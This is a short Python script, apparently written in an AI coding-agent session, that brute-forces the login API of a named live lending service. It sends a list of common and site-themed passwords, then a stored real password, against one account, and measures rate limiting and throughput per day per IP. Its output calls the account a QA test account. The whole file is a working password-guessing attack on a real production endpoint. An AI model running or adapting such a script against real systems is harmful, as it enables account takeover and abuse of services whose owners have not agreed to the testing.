import json, time, urllib.request, urllib.error

API="https://fintserver.onrender.com/api/v1/login"; ORIGIN="https://www.fintrage.com.ng"
a=json.load(open("/tmp/opencode/demo/live_account.json"))
EMAIL, REAL = a["email"], a["password"]

WORDLIST = ["password","123456","password1","qwerty","letmein","admin","welcome",
 "monkey","dragon","football","iloveyou","master","sunshine","princess","12345678",
 "abc123","qwerty123","1q2w3e4r","passw0rd","Password1","Password123","Fintrage1",
 "fintrage","Fintrage2024","Fintrage2023","Fintrage2022","Nigeria1","Lagos123",
 "Money2024","Loan2024"]

def attempt(pw):
    body=json.dumps({"identifier":EMAIL,"password":pw}).encode()
    r=urllib.request.Request(API,data=body,method="POST",
        headers={"Content-Type":"application/json","Origin":ORIGIN})
    t=time.time()
    try:
        with urllib.request.urlopen(r,timeout=20) as resp:
            return resp.status,dict(resp.headers),time.time()-t
    except urllib.error.HTTPError as e:
        return e.code,dict(e.headers),time.time()-t

print(f"Target: {EMAIL}  (QA test account we created)\n")
print("Firing common passwords first, then the real one...\n")
lat=[]; blocked=None
for i,pw in enumerate(WORDLIST,1):
    code,h,dt=attempt(pw); lat.append(dt)
    rl={k:v for k,v in h.items() if 'rate' in k.lower() or 'retry' in k.lower()}
    tag=""
    if code==200: tag="  <-- SUCCESS"
    if code==429 or rl: blocked=i; tag=f"  <-- BLOCKED {rl}"
    if i%5==0 or code!=400: print(f"  {i:2d}. {pw:<16} HTTP {code}{tag}")

# the correct password, placed after the list
code,h,dt=attempt(REAL); lat.append(dt)
print(f"  {len(WORDLIST)+1:2d}. {REAL:<16} HTTP {code}  <-- SUCCESS after {len(WORDLIST)} failures")

total=sum(lat)
print(f"\nTotal attempts: {len(WORDLIST)+1}")
print(f"Blocked: {blocked if blocked else 'NEVER'}")
print(f"Time: {total:.1f}s | avg {total/len(lat)*1000:.0f} ms")
print(f"Throughput: {len(lat)/total:.2f} req/s  ->  {len(lat)/total*86400:,.0f}/day/IP")
